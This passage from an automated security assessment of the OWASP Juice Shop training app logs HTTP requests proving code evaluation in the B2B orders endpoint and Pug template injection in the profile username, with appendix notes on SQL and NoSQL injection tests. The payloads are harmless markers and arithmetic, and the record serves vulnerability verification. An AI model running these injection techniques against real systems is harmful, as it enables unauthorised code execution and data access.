POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(vrfbe5e17bc86)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 39** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat: known name succeeds again
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(undefined)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrf4c487fff","orderNo":"664ae93e7e3c1cdf5a595fa86fbe8122","paymentDue":"2027-01-04T18:40:12.042Z"}
```

**Control · step 40** · `POST /b2b/v2/orders` as account-1 → 500, 2430 bytes

```text
Test agent: Repeat: second unknown identifier errors again
Verifier's observation: evaluation failed
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(vrfa9ec4d4ce1)"}

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

<title>/juice-shop/node_modules/notevil/index.js:380</title>
```

**Control · step 41** · `POST /b2b/v2/orders` as account-1 → 200, 106 bytes

```text
Test agent: Repeat: second known name succeeds again
Verifier's observation: evaluated without error
```

```http
POST /b2b/v2/orders HTTP/1.1

{"cid":"vrf4c487fff","orderLinesData":"1+(Number)"}

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"cid":"vrf4c487fff","orderNo":"664ae93e7e3c1cdf5a595fa86fbe8122","paymentDue":"2027-01-04T18:40:12.442Z"}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/b2b/v2/orders` as code.
- **Test** — Recorded 34 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions, unknown and known names.
- **Result** — Fresh unknown names in the declared input raised an evaluation error that names the language knows did not.
- **Verdict** — 🟠 **Verified without exploit.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /b2b/v2/orders
Responses  baseline 200, 106 B; crafted 500 · 200, 106 B · 200

the agent said: "orderLinesData is evaluated as code; referencing an undefined name should throw a ReferenceError causing a different status than referencing a defined global name, proving code evaluation without needing reflected output."
```

</details>

Cross-run key `routes/b2border.ts|code-eval` · files: `evidence/T-049-exchanges.json`, `evidence/T-049-poc.har`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-1.png`, `evidence/T-049-b2b-order-body-evaluated-by-notevil-in-vm-http-2.png` · [test details](#details-t-049)

### Template injection

<a id="t-035"></a>
#### 🟥 T-035 · Input compiled as template source — routes/userProfile.ts:90

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🟠 High, unchanged | CWE-1336 · injection | not-reviewed | 2026-12-21 18:43 UTC | [F-035](../../../../../../results/juice-shop/standard/20261220-120639_dev_125e6e13/appsec-assessment-juice-shop-standard.html#t-035) |

**What the test showed:** Template injection through username, because the answer holds the result of an expression sent in username.

- ✓ **Why this proves it:** Each answer holds the result of an expression the Verifier generated at random for it, so the backend evaluated the input.
- ✓ **All steps:** baseline input, steps 43, 53: 302; baseline input, read with /profile, steps 44, 54: 200; true condition, steps 45, 49, 55, 59: 302, the same answer; true condition, read with /profile, steps 46, 50, 56, 60: its result returned; false condition, steps 47, 51, 57, 61: 302, the same answer; false condition, read with /profile, steps 48, 52, 58, 62: its result returned. The Verifier generated the values at random.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Limits:** Only the cited requests are covered. Further effects such as a login bypass require separate proof.
- **Application screenshot:** none, no application page showing the confirmed effect was captured.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| 8 | `POST /profile` | account-1 | 302, 30 bytes |
| 9 | `GET /profile` | account-1 | 200, 5128 bytes |
| 10 | `POST /profile` | account-1 | 302, 30 bytes |
| 11 | `GET /profile` | account-1 | 200, 5126 bytes |
| 12 | `POST /profile` | account-1 | 302, 30 bytes |
| 13 | `GET /profile` | account-1 | 200, 5128 bytes |
| 14 | `POST /profile` | account-1 | 302, 30 bytes |
| 15 | `GET /profile` | account-1 | 200, 5126 bytes |
| 16 | `POST /profile` | account-1 | 302, 30 bytes |
| 17 | `GET /profile` | account-1 | 200, 5131 bytes |
| 18 | `POST /profile` | account-1 | 302, 30 bytes |
| 19 | `GET /profile` | account-1 | 200, 5129 bytes |
| 20 | `POST /profile` | account-1 | 302, 30 bytes |
| 21 | `GET /profile` | account-1 | 500, 1044 bytes |
| 22 | `POST /profile` | account-1 | 302, 30 bytes |
| … | 37 more in the HAR file | | |

##### Evidence images

![Evidence image evidence/T-035-input-compiled-as-template-source-http-1.png](evidence/T-035-input-compiled-as-template-source-http-1.png)

![Evidence image evidence/T-035-input-compiled-as-template-source-http-2.png](evidence/T-035-input-compiled-as-template-source-http-2.png)


##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-035-poc.har`.

The test agent chose the steps, excerpts and marks below; the Verifier found each in the record. After them follow, as the Verifier shows them, the steps the verdict also rests on that the test agent left out: 49, 50, 51, 52, 53, 54, 55, 56, 57, 58, 59, 60, 61, 62.

```text
Test agent's account: An attacker-controlled username containing a pug #{...} expression is evaluated server-side via eval(), letting arbitrary JS execute in the template compilation context; submitting #{'vrf3d07446c_'+(4891*1388)} caused the profile page to display the computed product 6788708 instead of the literal text, proving code evaluation.
```

**Normal request · step 43** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Baseline profile update with plain username
```

```http
POST /profile HTTP/1.1

username=vrf3d07446c_plain

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Normal request · step 44** · `GET /profile` as account-1 → 200, 5124 bytes

```text
Test agent: Baseline profile read shows plain username unmodified
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title>
```

**Attack · step 45** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit username containing pug expression #{'vrf3d07446c_'+(4891*1388)}
```

```http
POST /profile HTTP/1.1

username=#{'vrf3d07446c_'+(4891*1388)}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 46** · `GET /profile` as account-1 → 200, 5137 bytes

```text
Test agent: Profile page shows computed product 6788708, not the literal expression text
Verifier's observation: its result returned
⟦vrf3d07446c_6788708</p>⟧: server computed 4891*1388=6788708 server-side
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrf3d07446c_6788708</p>⟧
```

**Control · step 47** · `POST /profile` as account-1 → 302, 30 bytes

```text
Test agent: Submit alternate expression #{'vrf3d07446c_'+(4891+1388)}
```

```http
POST /profile HTTP/1.1

username=#{'vrf3d07446c_'+(4891+1388)}

HTTP/1.1 302 Found
location: /profile
content-type: text/plain; charset=utf-8

Found. Redirecting to /profile
```

**Outcome · step 48** · `GET /profile` as account-1 → 200, 5134 bytes

```text
Test agent: Profile page shows computed sum 6279, confirming server-side evaluation tracks the expression
Verifier's observation: its result returned
⟦vrf3d07446c_6279</p>⟧: server computed 4891+1388=6279 server-side
```

```http
GET /profile HTTP/1.1

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

⟦vrf3d07446c_6279</p>⟧
```

**Normal request · step 53** (baseline input) · `POST /profile` as account-1 → 302, 30 bytes

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=vrf3d07446c_plain⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Normal request · step 54** (baseline input, read with /profile) · `GET /profile` as account-1 → 200, 5124 bytes

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

⟦HTTP/1.1 200 OK⟧
content-type: text/html; charset=utf-8

⟦<!DOCTYPE html><html lang="en"><head><title>OWASP Juice Shop</title><meta charset="utf-8"><meta name="description" content=""><meta name="keywords" content=""><meta name="viewport" content="width=device-width, initial-scale=1.0"><link rel="icon" type="image/x-icon"⟧ href="./assets/public/favicon_js.ico"><link rel="stylesheet" href="/vendor/beercss/beer.min.css"><link rel="stylesheet" href="/vendor/material-icons/material-icons.css"><link rel="stylesheet" href="./assets/public/css/roboto.css" type="text/css"><link rel="stylesheet" href="./assets/public/css/userProfile.css" type="text/css"><script type="module" src="/vendor/beercss/beer.min.js"></script><style>body { background: #303030 !important; color: #FFFFFF !important; }
article { background: #3e3e3e !important; }
button.fill { background-color: #4f6f7a !important; color: #FFFFFF !important; }
.profile-field label { color: #FFFFFF !important; font-size: 13px !important; display: block !important; margin-bottom: 4px; }
.profile-field
[…] excerpt; full record in HAR
```

**Attack · step 49** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{'vrf3d07446c_'+(4891*1389)}
input, decoded: username=#{'vrf3d07446c_'+(4891*1389)}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%27vrf3d07446c_%27%2B%284891%2A1389%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 50** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5124 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf3d07446c_⟦6793599⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 51** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{'vrf3d07446c_'+(4891+1389)}
input, decoded: username=#{'vrf3d07446c_'+(4891+1389)}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%27vrf3d07446c_%27%2B%284891%2B1389%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 52** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf3d07446c_⟦6280⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 55** (true condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{'vrf3d07446c_'+(4891*1388)}
input, decoded: username=#{'vrf3d07446c_'+(4891*1388)}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%27vrf3d07446c_%27%2B%284891%2A1388%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 56** (true condition, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5124 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf3d07446c_⟦6788708⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 57** (false condition) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{'vrf3d07446c_'+(4891+1388)}
input, decoded: username=#{'vrf3d07446c_'+(4891+1388)}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%27vrf3d07446c_%27%2B%284891%2B1388%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 58** (false condition, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf3d07446c_⟦6279⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**Attack · step 59** (true condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{'vrf3d07446c_'+(4891*1389)}
input, decoded: username=#{'vrf3d07446c_'+(4891*1389)}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%27vrf3d07446c_%27%2B%284891%2A1389%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 60** (true condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5137 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5124 → 5137 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf3d07446c_⟦6793599⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" m
[…] excerpt; full record in HAR
```

**Attack · step 61** (false condition, second form) · `POST /profile` as account-1 → 302, 30 bytes

```text
input, decoded: #{'vrf3d07446c_'+(4891+1389)}
input, decoded: username=#{'vrf3d07446c_'+(4891+1389)}
Compared with the normal request in step 43: same status 302, the identical answer, compared in code over the whole body.
```

```http
POST /profile HTTP/1.1
authorization: [identity account-1]
content-type: application/x-www-form-urlencoded

⟦username=%23%7B%27vrf3d07446c_%27%2B%284891%2B1389%29%7D⟧

⟦HTTP/1.1 302 Found⟧
set-cookie: token=[session cookie]; Path=/
location: /profile
content-type: text/plain; charset=utf-8

⟦Found. Redirecting to /profile⟧
```

**Attack · step 62** (false condition, second form, read with /profile) · `GET /profile` as account-1 → 200, 5134 bytes

```text
its computed result in the answer: yes
Compared with the normal request in step 44: same status 200; the answer differs (5124 → 5134 characters).
```

```http
GET /profile HTTP/1.1
authorization: [identity account-1]

HTTP/1.1 200 OK
content-type: text/html; charset=utf-8

[…]: 5%; margin-left: 5%;"><p style="margin-top: 8px; color: #FFFFFF; text-align: center;">vrf3d07446c_⟦6280⟧</p><form action="./profile/image/file" style="margin-top: 16px; width: 90%; margin-right: auto; margin-left: auto;" method="post" enctype="multipart/form-data"><div class="profile-field"><label for="picture">File Upload:</label><input id="picture" type="file" accept="image/*" name="file" size="150" aria-label="Input for selecting the profile picture"></div><button class="fill" type="submit" style="margin-top: 8px; text-transform: capitalize;" aria-label="Button to upload the profile picture">Upload Picture</button></form><div class="breakLine" style="margin-top: 12px; margin-bottom: 12px; width: 90%; margin-right: auto; margin-left: auto;"><div class="line"><div></div></div><div class="textOnLine" style="color: #FFFFFF;">or</div><div class="line"><div></div></div></div><form action="./profile/image/url" style="margin-top: 8px; width: 90%; margin-right: auto; margin-left: auto;" meth
[…] excerpt; full record in HAR
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/profile` as code.
- **Test** — Recorded 52 HTTP responses, including responses to syntax-breaking and balanced inputs, true and false conditions.
- **Result** — Each control's freshly computed result appeared in its own answer.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   POST /profile
Responses  baseline 302, 30 B · 200, 5124 B; crafted 302 · 200 · 500 · 302, 30 B · 200, 5137 B · 200, 5134 B

the agent said: "The username field reaches eval() via the #{...} template marker in userProfile.ts:90 when usernameXssChallenge is enabled; sending #{...} with an embedded marker and arithmetic should cause the server to evaluate the expression and reflect its computed, marker-prefixed result on /profile."
```

</details>

Cross-run key `routes/userprofile.ts|CWE-1336` · files: `evidence/T-035-exchanges.json`, `evidence/T-035-poc.har`, `evidence/T-035-input-compiled-as-template-source-http-1.png`, `evidence/T-035-input-compiled-as-template-source-http-2.png` · [test details](#details-t-035)

## Appendix: test details

The test agent's plan and own words and the evidence review, per finding. They are not proof: a verdict rests only on the steps the Verifier checked.

<a id="details-t-007"></a>
<details>
<summary>T-007 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 3
  path: /rest/products/search
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 17
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a LIKE clause, so closing the quote and appending a
    UNION SELECT with a marker column returns the marker in the JSON product list, proving SQL injection.
- step: 21
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a LIKE clause, so closing the quote and appending a
    UNION SELECT with a marker column returns the marker in the JSON product list, proving SQL injection.
- step: 25
  path: /rest/products/search
  hypothesis: The q parameter is concatenated unescaped into a LIKE clause, so closing the quote and appending a
    UNION SELECT with a marker column returns the marker in the JSON product list, proving SQL injection.
```

**Test agent's explanation** (not proof)

```text
The Verifier's control-character probe on the q parameter showed a stable behavioural split: a single unbalanced quote caused a SQLite engine error (500) while the balanced counterpart returned 200, repeated twice (steps 4-5 and 10-11), with double-quote and backtick controls showing no such break (steps 6-9, 12-15). This proves the q value is concatenated unescaped into the raw SQL string at routes/search.ts:23 as described, confirming SQL injection. Attempts to further demonstrate data exfiltration via UNION SELECT marker columns (steps 17-28) failed due to column-count/query-structure mismatches in the vulnerable query's WHERE clause context, but the engine-error proof already establishes the injection primitive.
```

**Other observations** (not verified)

```text
Attempts to extract UNION SELECT marker data failed because the vulnerable query's WHERE clause structure (parenthesized LIKE conditions) does not align with a simple UNION SELECT at the attempted column counts; the injection primitive is nonetheless proven via the engine-error differential.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-007 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-007: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-007-22b38d0181804489-sql-injection-in-product-search-query-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-006"></a>
<details>
<summary>T-006 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/user/login
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
```

**Test agent's explanation** (not proof)

```text
The control-character probe on the email field in POST /rest/user/login shows a single quote causes a backend SQL engine error (500, engine_error=true) while its balanced counterpart (two quotes, closing the literal correctly) returns a normal 401 with no engine error, reproduced twice. This demonstrates the email value is interpolated unescaped into the raw SQL query at routes/login.ts:34, confirming the SQL injection: an attacker-controlled quote breaks out of the string literal, and a crafted quote+comment sequence (as in the finding's attack steps) would remove the password check and let the query return an arbitrary user row.
```

**Other observations** (not verified)

```text
Backend differentiates cleanly between unbalanced and balanced quote/backtick/doublequote sequences in the email field, consistent with raw string interpolation into SQL as described at routes/login.ts:34.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-006 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-006: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Evidence text and layout checks passed; no screenshot shown to the model (no screenshot was cleared: its page text held a credential value or marker-file content, or could not be read).
```

</details>

<a id="details-t-033"></a>
<details>
<summary>T-033 · variant variant-001: test plan, the test agent's explanation, technical QA</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 2
  path: /rest/products/:id/reviews
  hypothesis: If the noSqlCommand challenge path is active, id is concatenated unescaped into a $where JS expression,
    so id='1||true' makes the predicate always true and returns reviews for all products, while '1||false' behaves
    like plain '1' and returns only product 1's reviews.
- step: 10
  path: /rest/products/:id/reviews
  hypothesis: id is concatenated unescaped into a $where JS predicate; a true sub-predicate ANDed with the baseline
    keeps matching product 1 reviews, a false one suppresses them.
```

**Test agent's explanation** (not proof)

```text
The id path parameter in GET /rest/products/:id/reviews is concatenated unescaped into a MongoDB $where JavaScript predicate. Using js_predicate_template controls, true sub-predicates (556172===556172 and 558799!==556172) consistently produced the baseline's matching result (length 395), while false sub-predicates (556172===558799 and 558799!==558799) consistently suppressed it (length 30), reproduced twice each. This confirms attacker-controlled boolean injection into the server-side $where expression.
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
A confirmed verdict whose proof check passed is not reviewed (VER-046).
```

</details>
<details>
<summary>T-033 · variant variant-002: test plan, the test agent's explanation, technical QA</summary>

**Test agent's explanation** (not proof)

```text
not tested: the finding was already confirmed through variant-001
```

</details>
<details>
<summary>T-033: evidence review</summary>

#### Evidence review

Clear after 0 of 2 correction rounds and 1 reviews. The review judges how the evidence is presented, not the verdict. Screenshots a model reviewed: `evidence/T-033-2daf02f0b4f0df7b-nosql-where-injection-in-product-review-lookup-and-order-http-2.png`.

```text
Evidence text and layout checks passed; 1 screenshot reviewed.
```

</details>

<a id="details-t-034"></a>
<details>
<summary>T-034: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 4
  path: /rest/track-order/:id
  hypothesis: The id parameter is concatenated unsanitized into a MongoDB $where JS predicate, allowing injection
    that alters which orders are returned.
```

**Test agent's explanation** (not proof)

```text
The $where predicate injection point was reached (path parameter concatenated into query), and all requests returned 200 with the id reflected back verbatim in /data[0].orderId since no matching order documents exist for this account (order-history is empty, step 2). Because there are no real stored orders to match or fail to match, true and false predicate variants cannot be distinguished by any observation: the response is always the synthetic fallback object containing the injected string itself, not a database-driven true/false split. Two full control rounds (steps 5-14) on both pointer /data/0/orderId and /data produced identical response shapes for true, false, and baseline, showing only input reflection rather than a behavioural difference. This is a reflection artifact, not proof of injection; distinguishing true/false would require real backing order documents for the account, which were not available within the test budget.
```

**Other observations** (not verified)

```text
account-1 has no orders (order-history empty), so the $where predicate has no real documents to differentiate true/false matches.
Response bodies for baseline, true, and false controls all simply echo the injected id string back in orderId, indicating reflection rather than a database-driven boolean split.
Prerequisite read: GET /rest/order-history, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the selected observation reflects the test input
```

#### Technical QA

clear. 1 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No unresolved technical objections in the reviewed attempts.
QA interpretation from review 1. Step 1 (observed). Source confirms id is only truncated (not stripped) when challenge enabled, then concatenated into a $where JS predicate string at the sink.
QA interpretation from review 1. Step 2 (observed). Order-history for the test account is empty, so no real backing order documents exist to match against the $where predicate.
QA interpretation from review 1. Step 9 (observed). True/false/baseline predicate variants all return 200 with the input reflected verbatim via the synthetic fallback object, not a database-driven result.
QA interpretation from review 1. Step 15 (open). Reflection of input prevents distinguishing true vs false predicate evaluation; proof tool flagged missing proof due to reflection artifact rather than confirmed injection effect.
```

#### Evidence review

Not-reviewed after 0 of 2 correction rounds and 0 reviews. The review judges how the evidence is presented, not the verdict. No screenshot was shown to a model.

```text
Review not started: no confirmed variant to present.
```

</details>

<a id="details-t-062"></a>
<details>
<summary>T-062: test plan, the test agent's explanation, evidence review</summary>

**Test plan** (assumptions are not proof)

```yaml
- step: 6
  path: /rest/products/reviews
  hypothesis: The Verifier's control-character probe on this input, run before the declared experiment (VER-054)
- step: 9
  path: /rest/products/reviews
  hypothesis: Sending an operator object as id in PATCH /rest/products/reviews matches and overwrites reviews not
    authored by the caller, proving missing ownership check; a non-matching id updates nothing.
- step: 32
  path: /rest/products/reviews
  hypothesis: An $in operator naming a real review id belonging to another author (admin) causes the message overwrite
    to apply to it despite account-1 not owning it, while a nonexistent id does not match and leaves it unchanged.
```

**Other observations** (not verified)

```text
Prerequisite read: GET /rest/products/1/reviews, a request this finding's test needed but the assessment does not name (VER-047).
Experiment without proof: the probe stopped at step 7, where the write carrying control 'break $regex #1' got HTTP 500 and an engine error in its answer; with observe_path the probe reads only the observing GET, so the write's own answer is no observation of it
Experiment without proof: the selected text is part of a sent value, so its presence may be an echo
Experiment without proof: the selected JSON field is absent or null in every recorded answer; inspect read_response and select the result field with revise_observation
```

#### Technical QA

not-reviewed. 0 technical reviews and 0 correction rounds for this variant; the finding shares at most two rounds. QA does not assign the technical verdict.

```text
No proposed conclusion was reviewed.
```

#### Evidence review

